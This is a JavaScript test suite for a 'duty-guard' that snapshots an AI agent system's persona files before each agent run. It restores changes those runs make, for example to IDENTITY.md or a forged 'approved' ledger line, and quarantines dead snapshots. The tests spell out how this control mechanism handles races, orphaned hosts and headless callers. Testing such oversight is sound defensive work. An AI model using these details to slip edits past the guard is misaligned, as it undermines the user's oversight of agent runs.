  const io = { stdout: () => {}, stderr: (s) => err.push(s), env: { AOS_VAULT: vault(), AOS_CONFIG: path.join(home, 'agenticos.json') }, now: NOW };
  const gone = require('child_process').spawnSync(process.execPath, ['-e', '']).pid; // exited: ps cannot read its start
  assert.equal(G.main(['snapshot', 'tick', '--owner', String(gone)], io), 1);
  assert.match(err.join(''), /^duty-guard snapshot: cannot tell when the snapshot's owner \(pid \d+\) started/);
  assert.equal(fs.existsSync(snap), false, 'the duty does not run without its snapshot');
  for (const owner of [[], ['--owner', ''], ['--owner', '12x'], ['--owner', '0']]) {
    assert.equal(G.main(['snapshot', 'tick', ...owner], io), 2, `no owner it can name: ${owner.join(' ') || '(none)'}`);
  }
  assert.equal(G.main(['snapshot', 'tick', '--owner', String(process.pid)], io), 0);
  const { owner } = manifestOf(snap);
  assert.equal(owner.pid, process.pid, 'the pid it was given, not its parent');
  assert.ok(Number.isFinite(owner.start));
});

// PR 1 hardening part 4 (G8): a running turn that replaces a guarded folder with a file makes a later snapshot's one read
// of a path under it fail with ENOTDIR; that is nothing there (the older's copy is taken), never a throw that stops every
// later run until the turn's own check.
test('a guarded folder replaced by a file never makes a later snapshot throw: it takes the older\'s copy (G8)', () => {
  for (const order of [['a', 'b'], ['b', 'a']]) {
    const v = vault();
    const root = path.dirname(guard());
    const dir = (slug) => path.join(root, slug);
    const duties = path.join(v, 'persona', 'duties');
    G.snapshot({ vault: v, slug: 'a', dir: dir('a'), now: NOW }); // records persona/duties/tick.md
    fs.rmSync(duties, { recursive: true });
    fs.writeFileSync(duties, 'a file where the folder was\n'); // run a's turn
    G.snapshot({ vault: v, slug: 'b', dir: dir('b'), now: NOW });
    assert.equal(manifestOf(dir('b')).files['persona/duties/tick.md'], manifestOf(dir('a')).files['persona/duties/tick.md'], 'b records a\'s entry');
    for (const slug of order) G.check({ vault: v, slug, dir: dir(slug), now: NOW, notify: () => {} });
    assert.equal(fs.readFileSync(path.join(duties, 'tick.md'), 'utf8'), 'tick duty\n', `${order.join(' then ')}: the folder is back`);
  }
});

// PR 1 hardening part 4, fix round 1 (K1): a Codex turn's snapshot records its host when the host starts (hostStarted),
// and stays live while its owner or that host runs. A worker killed with kill -9 while its host runs on leaves a snapshot
// no other run's settle (a snapshot, a user write) checks away: it is inherited from and recorded into until the host is
// gone, and then the next settle restores what the orphaned host wrote meanwhile too.
test('a snapshot stays live while its recorded host runs, though its owner is gone; the next settle after the host exits checks it (K1)', async () => {
  const v = vault();
  const root = path.dirname(guard());
  const home = path.dirname(root);
  const dir = (slug) => path.join(root, slug);
  const identity = path.join(v, 'persona', 'IDENTITY.md');
  const playbook = path.join(v, 'persona', 'PLAYBOOK.md');
  const host = require('child_process').spawn(process.execPath, ['-e', 'setInterval(() => {}, 1 << 30)'], { stdio: 'ignore' });
  try {
    const start = require('../lib/teams.js').processStart(host.pid);
    assert.ok(Number.isFinite(start));
    G.snapshot({ vault: v, slug: 'agents-chat-assistant', dir: dir('agents-chat-assistant'), now: NOW, owner: deadOwner() });
    assert.equal(G.hostStarted(dir('agents-chat-assistant'), { pid: host.pid, start }), true);
    assert.deepEqual(manifestOf(dir('agents-chat-assistant')).host, { pid: host.pid, start });
    fs.writeFileSync(identity, 'tampered by the turn\n');
    // an unrelated user write, another run's snapshot and the reaper's look: none checks it while the host runs
    const notes = [];
    G.accept({ vault: v, home, paths: [playbook], notify: (t, m) => notes.push(m) }, () => fs.writeFileSync(playbook, '# Playbook, by the user\n'));
    G.snapshot({ vault: v, slug: 'tick', dir: dir('tick'), now: NOW, notify: (t, m) => notes.push(m) });
    assert.equal(G.checkLeftover({ vault: v, dir: dir('agents-chat-assistant'), notify: (t, m) => notes.push(m) }), null);
    assert.deepEqual(notes, [], 'nothing was checked');
    assert.ok(fs.existsSync(path.join(dir('agents-chat-assistant'), 'manifest.json')), 'left in place');
    assert.equal(fs.readFileSync(identity, 'utf8'), 'tampered by the turn\n');
    assert.equal(manifestOf(dir('tick')).files['persona/IDENTITY.md'], manifestOf(dir('agents-chat-assistant')).files['persona/IDENTITY.md'], 'tick inherits its baseline');
    // the orphaned host writes again, then exits
    fs.writeFileSync(identity, 'tamper2\n');
    host.kill('SIGKILL');
    await require('events').once(host, 'exit');
    G.accept({ vault: v, home, paths: [playbook], notify: (t, m) => notes.push(m) }, () => fs.writeFileSync(playbook, '# Playbook, by the user again\n'));
    assert.equal(fs.readFileSync(identity, 'utf8'), '# Atlas\n', 'the next settle restores the orphan\'s writes');
    assert.equal(fs.existsSync(dir('agents-chat-assistant')), false);
    assert.equal(notes.length, 1, 'its check notified once');
    assert.equal(fs.readFileSync(playbook, 'utf8'), '# Playbook, by the user again\n', 'the user\'s writes stand');
    assert.deepEqual(G.check({ vault: v, slug: 'tick', dir: dir('tick'), now: NOW, notify: () => assert.fail('clean') }).restored, []);
  } finally { host.kill('SIGKILL'); }
});

test('a leftover snapshot whose owner died within its run\'s life is checked and removed by the next snapshot, and a later edit is kept (A1)', () => {
  const v = vault();
  const root = path.dirname(guard());
  const dir = (slug) => path.join(root, slug);
  const identity = path.join(v, 'persona', 'IDENTITY.md');
  G.snapshot({ vault: v, slug: 'agents-chat-assistant', dir: dir('agents-chat-assistant'), now: NOW, owner: deadOwner() });
  fs.writeFileSync(identity, 'tampered by a turn that was killed\n');
  const notes = [];
  G.snapshot({ vault: v, slug: 'tick', dir: dir('tick'), now: NOW, notify: (t, m) => notes.push(m) });
  assert.equal(fs.readFileSync(identity, 'utf8'), '# Atlas\n', 'its tamper is restored');
  assert.equal(fs.existsSync(dir('agents-chat-assistant')), false, 'and it is gone');
  assert.equal(notes.length, 1, 'its check notified, as the run\'s own would have');
  assert.match(notes[0], /a run that died/);
  // the flag says a run died, and whose (final review F5): never that a duty wrote it
  const state = fs.readFileSync(path.join(v, 'persona', 'STATE.md'), 'utf8');
  assert.match(state, /a run that died \(assistant's chat turn\) left guarded file\(s\) persona\/IDENTITY\.md changed — restored, the changed version kept in persona\/journal\/logs\/guard-agents-chat-assistant-.* \(guard\); a change made since it died may be among these/);
  assert.doesNotMatch(state, /duty 'agents-chat-assistant'/);
  assert.deepEqual(G.check({ vault: v, slug: 'tick', dir: dir('tick'), now: NOW, notify: () => assert.fail('clean') }).restored, []);
  // an edit made outside accept() after that (the user's own): the next snapshot no longer inherits the dead baseline
  fs.writeFileSync(identity, '# Atlas, edited by hand\n');
  G.snapshot({ vault: v, slug: 'tick', dir: dir('tick'), now: NOW });
  assert.deepEqual(G.check({ vault: v, slug: 'tick', dir: dir('tick'), now: NOW, notify: () => assert.fail('clean') }).restored, []);
  assert.equal(fs.readFileSync(identity, 'utf8'), '# Atlas, edited by hand\n', 'the edit stays');
});

// Final review F5 (overrules A8's "checked, removed"): a dead snapshot cannot tell its run's writes from the user's own
// made since the run died, which /feedback, a skill install or a hand edit make outside accept(). One with no owner (left
// from before owners were recorded, so `aos upgrade` meets it) and one older than its run's longest possible life (the
// manifest's lifeMs: a duty's PERSONA_TIMEOUT plus grace, a Codex chat turn's AGENT_TURN_LIFE) is quarantined with a
// notice that lists what differs from it, and nothing is restored. One with nothing differing goes quietly.
const items = (v) => {
  const dir = path.join(v, 'brain', 'notifications', String(new Date().getFullYear()));
  return fs.existsSync(dir) ? fs.readdirSync(dir).map((n) => fs.readFileSync(path.join(dir, n), 'utf8')) : [];
};
test('a dead snapshot with no owner, or older than its run\'s life, is quarantined with a notice listing what differs, never restored (F5)', () => {
  const settles = {
    'a snapshot': (v, root, notify) => G.snapshot({ vault: v, slug: 'tick', dir: path.join(root, 'tick'), now: NOW, notify }),
    'accept()': (v, root, notify) => G.accept({ vault: v, home: path.dirname(root), paths: [path.join(v, 'persona', 'PLAYBOOK.md')], notify }, () => fs.writeFileSync(path.join(v, 'persona', 'PLAYBOOK.md'), '# Playbook, by the user\n')),
    'the reaper (checkLeftover)': (v, root, notify) => G.checkLeftover({ vault: v, dir: path.join(root, 'agents-chat-assistant'), now: NOW, notify }),
  };
  for (const kind of ['no owner (written before owners were recorded)', 'older than its run\'s life']) {
    for (const [how, settle] of Object.entries(settles)) {
      const label = `${kind}, settled by ${how}`;
      const v = vault();
      const root = path.dirname(guard());
      const home = path.dirname(root);
      const snap = path.join(root, 'agents-chat-assistant');
      const identity = path.join(v, 'persona', 'IDENTITY.md');
      const rule = path.join(v, 'brain', 'memory', 'feedback', 'no-mondays.md');
      G.snapshot({ vault: v, slug: 'agents-chat-assistant', dir: snap, now: NOW, owner: deadOwner(), lifeMs: 60 * 60 * 1000 });
      const m = manifestOf(snap);
      if (kind.startsWith('no owner')) { delete m.owner; delete m.seq; delete m.lifeMs; } else m.taken = Date.now() - 61 * 60 * 1000;
      fs.writeFileSync(path.join(snap, 'manifest.json'), JSON.stringify(m));
      // the user's own writes since the run died, outside accept(): a feedback rule (/feedback) and a hand edit
      fs.mkdirSync(path.dirname(rule), { recursive: true });
      fs.writeFileSync(rule, '# No meetings on Mondays\n');
      fs.writeFileSync(identity, '# Atlas, edited by hand\n');
      const notes = [];
      const r = settle(v, root, (t, msg) => notes.push(msg));
      assert.equal(fs.readFileSync(identity, 'utf8'), '# Atlas, edited by hand\n', `${label}: nothing is put back`);
      assert.equal(fs.readFileSync(rule, 'utf8'), '# No meetings on Mondays\n', `${label}: nothing is moved aside`);
      assert.equal(fs.existsSync(snap), false, `${label}: out of the way`);
      const q = fs.readdirSync(path.join(home, 'agenticos-duty-guard-quarantine'));
      assert.equal(q.length, 1, label);
      assert.ok(fs.existsSync(path.join(home, 'agenticos-duty-guard-quarantine', q[0], 'files', 'persona', 'IDENTITY.md')), `${label}: its copies kept for review`);
      const notice = items(v);
      assert.equal(notice.length, 1, `${label}: one notice`);
      assert.match(notice[0], /from: "duty-guard"/);
      assert.match(notice[0], /nothing was put back/i, label);
      assert.match(notice[0], /persona\/IDENTITY\.md/, `${label}: it lists what differs`);
      assert.match(notice[0], /brain\/memory\/feedback\/no-mondays\.md/, label);
      assert.equal(notes.length, 1, `${label}: with a banner`);
      assert.doesNotMatch(fs.readFileSync(path.join(v, 'persona', 'STATE.md'), 'utf8'), /restored/, `${label}: no restore flag`);
      if (how.startsWith('the reaper')) assert.deepEqual([r.restored, r.quarantined], [[], true], label);
    }
  }
});

test('a dead snapshot past its life with nothing differing goes quietly: no notice, no quarantine (F5)', () => {
  const v = vault();
  const root = path.dirname(guard());
  const snap = path.join(root, 'agents-chat-assistant');
  G.snapshot({ vault: v, slug: 'agents-chat-assistant', dir: snap, now: NOW, owner: deadOwner() });
  const m = manifestOf(snap);
  delete m.owner;
  fs.writeFileSync(path.join(snap, 'manifest.json'), JSON.stringify(m));
  G.snapshot({ vault: v, slug: 'tick', dir: path.join(root, 'tick'), now: NOW, notify: () => assert.fail('nothing to say') });
  assert.equal(fs.existsSync(snap), false);
  assert.equal(fs.existsSync(path.join(path.dirname(root), 'agenticos-duty-guard-quarantine')), false);
  assert.deepEqual(items(v), []);
});

test('a snapshot records its run\'s longest life: a duty\'s PERSONA_TIMEOUT plus grace, or the caller\'s lifeMs (F5)', () => {
  const v = vault();
  const root = path.dirname(guard());
  G.snapshot({ vault: v, slug: 'a', dir: path.join(root, 'a'), now: NOW });
  assert.equal(manifestOf(path.join(root, 'a')).lifeMs, G.DUTY_LIFE_MS, 'a duty\'s by default');
  G.snapshot({ vault: v, slug: 'b', dir: path.join(root, 'b'), now: NOW, lifeMs: 12345 });
  assert.equal(manifestOf(path.join(root, 'b')).lifeMs, 12345);
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'guard-cfg-'));
  const io = (env) => ({ stdout: () => {}, stderr: () => {}, env: { AOS_VAULT: v, AOS_CONFIG: path.join(home, 'agenticos.json'), ...env }, now: NOW });
  assert.equal(G.main(['snapshot', 'c', '--owner', String(process.pid)], io({ PERSONA_TIMEOUT: '600' })), 0);
  assert.equal(manifestOf(path.join(home, 'agenticos-duty-guard', 'c')).lifeMs, 600 * 1000 + G.LIFE_GRACE_MS);
  assert.equal(G.main(['snapshot', 'd', '--owner', String(process.pid)], io({ PERSONA_TIMEOUT: 'soon' })), 0);
  assert.equal(manifestOf(path.join(home, 'agenticos-duty-guard', 'd')).lifeMs, G.DUTY_LIFE_MS, 'an unreadable timeout is the default');
});

test('accept() checks a dead snapshot before it writes, so the user\'s write is not refused by a run that is gone (A1)', () => {
  const v = vault();
  const root = path.dirname(guard());
  const identity = path.join(v, 'persona', 'IDENTITY.md');
  G.snapshot({ vault: v, slug: 'agents-chat-assistant', dir: path.join(root, 'agents-chat-assistant'), now: NOW, owner: deadOwner() });
  fs.writeFileSync(identity, 'tampered\n');
  const notes = [];
  G.accept({ vault: v, home: path.dirname(root), paths: [identity], notify: (t, m) => notes.push(m) }, () => fs.writeFileSync(identity, '# Atlas, as the user approved\n'));
  assert.equal(fs.readFileSync(identity, 'utf8'), '# Atlas, as the user approved\n');
  assert.equal(fs.existsSync(path.join(root, 'agents-chat-assistant')), false);
  assert.equal(notes.length, 1);
});

test('inherit never writes through a link in the snapshot folder when older snapshots disagree (A8)', () => {
  const v = vault();
  const root = path.dirname(guard());
  const dir = (slug) => path.join(root, slug);
  const outside = fs.mkdtempSync(path.join(os.tmpdir(), 'guard-outside-'));
  const agent = path.join(v, 'persona', 'x');
  fs.mkdirSync(agent);
  fs.writeFileSync(path.join(agent, 'IDENTITY.md'), 'You are x.\n');
  G.snapshot({ vault: v, slug: 'p', dir: dir('p'), now: NOW }); // records persona/x/IDENTITY.md
  fs.rmSync(agent, { recursive: true });
  fs.symlinkSync(outside, agent);
  // q is taken while p is out of sight, so the two disagree: q records persona/x as a link
  fs.renameSync(path.join(dir('p'), 'manifest.json'), path.join(dir('p'), 'manifest.hidden'));
  G.snapshot({ vault: v, slug: 'q', dir: dir('q'), now: NOW });
  fs.renameSync(path.join(dir('p'), 'manifest.hidden'), path.join(dir('p'), 'manifest.json'));
  fs.unlinkSync(agent);
  G.snapshot({ vault: v, slug: 'r', dir: dir('r'), now: NOW });
  assert.deepEqual(fs.readdirSync(outside), [], 'nothing is written outside the snapshot folder');
  const r = manifestOf(dir('r')).files;
  assert.ok(!('persona/x' in r && 'persona/x/IDENTITY.md' in r), 'never an entry under a recorded parent');
});

test('a damaged live snapshot is quarantined with a notice instead of stopping every later run (A8)', () => {
  const v = vault();
  const home = path.dirname(path.dirname(guard()));
  const root = path.join(home, 'agenticos-duty-guard');
  const identity = path.join(v, 'persona', 'IDENTITY.md');
  G.snapshot({ vault: v, slug: 'tick', dir: path.join(root, 'tick'), now: NOW });
  fs.writeFileSync(identity, '# Atlas, edited\n');
  fs.rmSync(path.join(root, 'tick', 'files', 'persona', 'IDENTITY.md')); // its stored copy is gone
  const notes = [];
  G.snapshot({ vault: v, slug: 'agents-chat-assistant', dir: path.join(root, 'agents-chat-assistant'), now: NOW, notify: (t, m) => notes.push([t, m]) });
  assert.equal(fs.existsSync(path.join(root, 'tick')), false, 'moved aside');
  const q = fs.readdirSync(path.join(home, 'agenticos-duty-guard-quarantine'));
  assert.equal(q.length, 1);
  assert.match(q[0], /^tick-/);
  const items = fs.readdirSync(path.join(v, 'brain', 'notifications', String(new Date().getFullYear())));
  assert.equal(items.length, 1);
  const item = fs.readFileSync(path.join(v, 'brain', 'notifications', String(new Date().getFullYear()), items[0]), 'utf8');
  assert.match(item, /from: "duty-guard"/);
  assert.match(item, /tick/);
  assert.match(item, /skipped/);
  assert.equal(notes.length, 1, 'with a banner');
  // its paths come from disk: the edit made since the damaged snapshot is the new baseline
  assert.deepEqual(G.check({ vault: v, slug: 'agents-chat-assistant', dir: path.join(root, 'agents-chat-assistant'), now: NOW, notify: () => assert.fail('clean') }).restored, []);
  assert.equal(fs.readFileSync(identity, 'utf8'), '# Atlas, edited\n');
});

test('the ledger: a line appended through accept() while snapshots run survives every check, and a forged one refuses it (A8)', () => {
  for (const order of [['a', 'b'], ['b', 'a']]) {
    const v = vault();
    const root = path.dirname(guard());
    const dir = (slug) => path.join(root, slug);
    const ledger = path.join(v, 'persona', 'ledger.jsonl');
    G.snapshot({ vault: v, slug: 'a', dir: dir('a'), now: NOW });
    fs.appendFileSync(ledger, '{"schema":1,"event":"filed","slug":"by-a-duty"}\n');
    G.accept({ vault: v, home: path.dirname(root), paths: [ledger] }, () => fs.appendFileSync(ledger, '{"schema":1,"event":"approved","slug":"by-the-user"}\n'));
    G.snapshot({ vault: v, slug: 'b', dir: dir('b'), now: NOW });
    const results = order.map((slug) => G.check({ vault: v, slug, dir: dir(slug), now: NOW, notify: () => assert.fail('nothing to restore') }));
    assert.deepEqual(results.map((r) => r.restored), [[], []], order.join(' then '));
    const text = fs.readFileSync(ledger, 'utf8');
    assert.ok(text.includes('by-the-user') && text.includes('by-a-duty') && text.includes('old-one'), order.join(' then '));
  }
  // a running duty forged a line: the user's ledger write is refused, and the check takes the forgery out
  const v = vault();
  const root = path.dirname(guard());
  const ledger = path.join(v, 'persona', 'ledger.jsonl');
  G.snapshot({ vault: v, slug: 'a', dir: path.join(root, 'a'), now: NOW });
  fs.appendFileSync(ledger, '{"schema":1,"event":"approved","slug":"forged"}\n');
  assert.throws(() => G.accept({ vault: v, home: path.dirname(root), paths: [ledger] }, () => assert.fail('no write')), /A running duty changed persona\/ledger\.jsonl; try again when it ends\./);
  G.check({ vault: v, slug: 'a', dir: path.join(root, 'a'), now: NOW, notify: () => {} });
  assert.ok(!fs.readFileSync(ledger, 'utf8').includes('forged'));
});

test('a headless caller is never the user: accept() runs its write unrecorded, so the check still restores it (A7)', () => {
  const v = vault();
  const root = path.dirname(guard());
  const identity = path.join(v, 'persona', 'IDENTITY.md');
  G.snapshot({ vault: v, slug: 'a', dir: path.join(root, 'a'), now: NOW });
  G.accept({ vault: v, home: path.dirname(root), env: { AOS_HEADLESS: '1' }, paths: [identity] }, () => fs.writeFileSync(identity, '# Atlas, by a run\n'));
  const r = G.check({ vault: v, slug: 'a', dir: path.join(root, 'a'), now: NOW, notify: () => {} });
  assert.deepEqual(r.restored.map((x) => x.path), ['persona/IDENTITY.md']);
  assert.equal(fs.readFileSync(identity, 'utf8'), '# Atlas\n');
});

// Hardening fix round 1 (H2): a stored copy and its recorded hash come from one read, so a write that lands between the
// moment the guard lists a file and the moment it copies it can never make a live snapshot look damaged.
test('a write between listing and copying a file never leaves a stored copy that disagrees with its hash (H2)', () => {
  const v = vault();
  const home = path.dirname(path.dirname(guard()));
  const root = path.join(home, 'agenticos-duty-guard');
  const identity = path.join(v, 'persona', 'IDENTITY.md');
  const stored = (slug) => path.join(root, slug, 'files', 'persona', 'IDENTITY.md');
  const recorded = (slug) => manifestOf(path.join(root, slug)).files['persona/IDENTITY.md'];
  const sha = (file) => `sha256:${require('crypto').createHash('sha256').update(fs.readFileSync(file)).digest('hex')}`;
  /** fn() with fs.readFileSync wrapped: once armed(), the first read of IDENTITY.md is answered, then the file changes.
   *  → whether that change landed (G7: the race is proved to have happened before its outcome is judged). */
  const racing = (fn) => {
    const real = fs.readFileSync;
    let armed = false;
    let fired = false;
    fs.readFileSync = function (p, ...rest) {
      const out = real.call(fs, p, ...rest);
      if (armed && typeof p === 'string' && path.resolve(p) === identity) { armed = false; fired = true; fs.writeFileSync(identity, '# Atlas, changed between the reads\n'); }
      return out;
    };
    try { fn(() => { armed = true; }); } finally { fs.readFileSync = real; }
    return fired;
  };
  const changed = () => fs.readFileSync(identity, 'utf8') === '# Atlas, changed between the reads\n';
  // a snapshot: listGuarded reads the file, then inherit's readEntry reads it again (the read it stores and records)
  assert.ok(racing((arm) => { arm(); G.snapshot({ vault: v, slug: 'a', dir: path.join(root, 'a'), now: NOW }); }) && changed(), 'the file changed between the reads');
  assert.equal(recorded('a'), sha(stored('a')), 'the snapshot records the bytes it stored');
  // a user write through accept: its record lists the file after the write, then recordEntry reads it again to store it
  assert.ok(racing((arm) => G.accept({ vault: v, home, paths: [identity] }, () => { fs.writeFileSync(identity, '# Atlas, as the user approved\n'); arm(); })) && changed(), 'the file changed between the reads');
  assert.equal(recorded('a'), sha(stored('a')), 'accept records the bytes it stored');
  // so the next snapshot finds it intact: nothing is quarantined, and the run that owns it stays guarded
  G.snapshot({ vault: v, slug: 'b', dir: path.join(root, 'b'), now: NOW });
  assert.equal(fs.existsSync(path.join(home, 'agenticos-duty-guard-quarantine')), false);
  assert.ok(fs.existsSync(path.join(root, 'a', 'manifest.json')), 'a is still live');
  assert.equal(fs.readdirSync(path.join(v, 'brain')).includes('notifications'), false, 'and no damaged-snapshot notice');
});

// Hardening fix round 2 (H3): one read of a file both decides (does an older live snapshot disagree with it?) and is what
// gets recorded. A tamper landing between the listing and that read is compared, found to differ from the older
// snapshot, and the older baseline is recorded, so no check ever puts the tamper back, whichever ends first.
test('a tamper between the listing and the read still loses to the older live snapshot\'s baseline, whichever check ends first (H3)', () => {
  for (const order of [['a', 'b'], ['b', 'a']]) {
    const v = vault();
    const root = path.dirname(guard());
    const dir = (slug) => path.join(root, slug);
    const identity = path.join(v, 'persona', 'IDENTITY.md');
    G.snapshot({ vault: v, slug: 'a', dir: dir('a'), now: NOW }); // run a's baseline: '# Atlas\n'
    const baseline = manifestOf(dir('a')).files['persona/IDENTITY.md'];
    // run a tampers while b's snapshot is listing: the first read of IDENTITY.md is answered, then the file changes
    const real = fs.readFileSync;
    let fired = false;
    fs.readFileSync = function (p, ...rest) {
      const out = real.call(fs, p, ...rest);
      if (!fired && typeof p === 'string' && path.resolve(p) === identity) { fired = true; fs.writeFileSync(identity, '# Atlas, tampered by a\n'); }
      return out;
    };
    try { G.snapshot({ vault: v, slug: 'b', dir: dir('b'), now: NOW }); } finally { fs.readFileSync = real; }
    assert.ok(fired, `${order.join(' then ')}: the tamper landed during b's snapshot`);
    assert.equal(fs.readFileSync(identity, 'utf8'), '# Atlas, tampered by a\n');
    assert.equal(manifestOf(dir('b')).files['persona/IDENTITY.md'], baseline, `${order.join(' then ')}: b records a's baseline`);
    assert.equal(fs.readFileSync(path.join(dir('b'), 'files', 'persona', 'IDENTITY.md'), 'utf8'), '# Atlas\n', 'and stores it');
    for (const slug of order) G.check({ vault: v, slug, dir: dir(slug), now: NOW, notify: () => {} });
    assert.equal(fs.readFileSync(identity, 'utf8'), '# Atlas\n', `${order.join(' then ')}: the original stays`);
  }
});

// R9: two runs of one duty can overlap (a slow run and the next tick's). Each takes its own snapshot folder, the slug's
// plus its run (`<slug>@<run>`: run-duty.sh passes --run "$$"), so the second never deletes the first's, and each check
// addresses its own: what run A changed before run B's snapshot comes back at A's check, and what B changed at B's.
test('two overlapping runs of one duty: each has its own snapshot, and each check restores its own run\'s changes (R9)', () => {
  const v = vault();
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'guard-cfg-'));
  const root = path.join(home, 'agenticos-duty-guard');
  const keep = path.join(v, 'persona', 'journal', 'logs');
  const out = [];
  const err = [];
  const io = { stdout: (s) => out.push(s), stderr: (s) => err.push(s), env: { AOS_VAULT: v, AOS_CONFIG: path.join(home, 'agenticos.json') }, now: NOW };
  const identity = path.join(v, 'persona', 'IDENTITY.md');
  const duty = path.join(v, 'persona', 'duties', 'tick.md');
  const [a, b] = [process.pid, process.ppid].map(String); // two live runs: this process and its parent
  assert.equal(G.main(['snapshot', 'tick', '--owner', a, '--run', a], io), 0, err.join(''));
  fs.writeFileSync(identity, 'run a was here\n'); // run A's tamper
  assert.equal(G.main(['snapshot', 'tick', '--owner', b, '--run', b], io), 0, err.join(''));
  assert.deepEqual(fs.readdirSync(root).sort(), [`tick@${a}`, `tick@${b}`].sort(), 'each run its own snapshot');
  assert.equal(G.guardDir('tick', home, a), path.join(root, `tick@${a}`));
  out.length = 0;
  assert.equal(G.main(['check', 'tick', '--run', a, '--keep', keep], io), G.EXIT_RESTORED);
  assert.deepEqual(JSON.parse(out.join('')).restored.map((r) => r.path), ['persona/IDENTITY.md'], 'run A\'s change');
  assert.equal(fs.readFileSync(identity, 'utf8'), '# Atlas\n');
  assert.deepEqual(fs.readdirSync(root), [`tick@${b}`], 'run B\'s snapshot is untouched');
  fs.writeFileSync(duty, 'run b was here\n'); // run B's tamper
  out.length = 0;
  assert.equal(G.main(['check', 'tick', '--run', b, '--keep', keep], io), G.EXIT_RESTORED);
  assert.deepEqual(JSON.parse(out.join('')).restored.map((r) => r.path), ['persona/duties/tick.md'], 'run B\'s change, and not A\'s again');
  assert.equal(fs.readFileSync(duty, 'utf8'), 'tick duty\n');
  assert.deepEqual(fs.readdirSync(root), []);
  assert.match(fs.readFileSync(path.join(v, 'persona', 'STATE.md'), 'utf8'), /duty 'tick' wrote guarded file\(s\) persona\/duties\/tick\.md/, 'its flag names the duty');
  // a --run that is not a run id is a usage error
  for (const run of ['', '../x', 'a b']) assert.equal(G.main(['check', 'tick', '--run', run], io), 2, `--run ${JSON.stringify(run)}`);
});

// R9: a second live run that names a folder another live run's snapshot holds (as a caller that passes no run does) is
// refused, never handed that folder: the first's snapshot stays and its check still runs.
test('a snapshot never takes over a folder another live run\'s snapshot holds: refused, the first one kept (R9)', () => {
  const v = vault();
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'guard-cfg-'));
  const snap = path.join(home, 'agenticos-duty-guard', 'tick');
  const err = [];
  const io = { stdout: () => {}, stderr: (s) => err.push(s), env: { AOS_VAULT: v, AOS_CONFIG: path.join(home, 'agenticos.json') }, now: NOW };
  const identity = path.join(v, 'persona', 'IDENTITY.md');
  assert.equal(G.main(['snapshot', 'tick', '--owner', String(process.pid)], io), 0);
  fs.writeFileSync(identity, 'the first run was here\n');
  assert.equal(G.main(['snapshot', 'tick', '--owner', String(process.ppid)], io), 1);
  assert.match(err.join(''), /another live run \(pid \d+\) holds the snapshot tick/);
  assert.equal(manifestOf(snap).owner.pid, process.pid, 'the first run\'s snapshot is kept');
  assert.equal(G.main(['check', 'tick'], io), G.EXIT_RESTORED);
  assert.equal(fs.readFileSync(identity, 'utf8'), '# Atlas\n');
  // the same run taking its snapshot again (one worker's next Codex turn) replaces its own
  G.snapshot({ vault: v, slug: 'tick', dir: snap, now: NOW });
  G.snapshot({ vault: v, slug: 'tick', dir: snap, now: NOW });
  assert.deepEqual(G.check({ vault: v, slug: 'tick', dir: snap, now: NOW, notify: () => assert.fail('clean') }).restored, []);
});

// R9: the F5 rules hold per run folder. A dead run of a duty, within its life, is checked as its own check would have
// been (its flag names the duty, not the folder); one past its life restores nothing and is quarantined; and neither
// touches the live run of the same duty.
test('per run folder: a dead run within its life is checked under its duty\'s name, one past it quarantined, the live run kept (R9, F5)', () => {
  for (const kind of ['within its life', 'past its life']) {
    const v = vault();
    const home = fs.mkdtempSync(path.join(os.tmpdir(), 'guard-cfg-'));
    const identity = path.join(v, 'persona', 'IDENTITY.md');
    const dead = G.guardDir('tick', home, '4242');
    const live = G.guardDir('tick', home, String(process.pid));
    G.snapshot({ vault: v, slug: 'tick', dir: dead, now: NOW, owner: deadOwner() });
    if (kind === 'past its life') { const m = manifestOf(dead); m.taken = Date.now() - G.DUTY_LIFE_MS - 60 * 1000; fs.writeFileSync(path.join(dead, 'manifest.json'), JSON.stringify(m)); }
    fs.writeFileSync(identity, 'changed since the dead run began\n');
    const notes = [];
    G.snapshot({ vault: v, slug: 'tick', dir: live, now: NOW, notify: (t, m) => notes.push(m) });
    assert.equal(fs.existsSync(dead), false, `${kind}: the dead run's folder is dealt with`);
    assert.ok(fs.existsSync(path.join(live, 'manifest.json')), `${kind}: the live run's is there`);
    const state = fs.readFileSync(path.join(v, 'persona', 'STATE.md'), 'utf8');
    if (kind === 'within its life') {
      assert.equal(fs.readFileSync(identity, 'utf8'), '# Atlas\n', 'checked: restored');
      assert.match(state, /a run that died \(duty 'tick'\)/, 'its flag names the duty');
    } else {
      assert.equal(fs.readFileSync(identity, 'utf8'), 'changed since the dead run began\n', 'past its life: nothing put back');
      const q = fs.readdirSync(path.join(home, 'agenticos-duty-guard-quarantine'));
      assert.equal(q.length, 1);
      assert.match(q[0], /^tick@4242-/, 'the quarantined folder keeps the run\'s name');
      const notice = items(v);
      assert.equal(notice.length, 1);
      assert.match(notice[0], /changes for you to review: tick"/, 'the notice names the duty, not its run\'s folder (fix round 1, M8)');
      assert.doesNotMatch(state, /restored/);
    }
    assert.equal(notes.length, 1, kind);
    assert.deepEqual(G.check({ vault: v, slug: 'tick', dir: live, now: NOW, notify: () => assert.fail('clean') }).restored, [], `${kind}: the live run's check is clean`);
  }
});
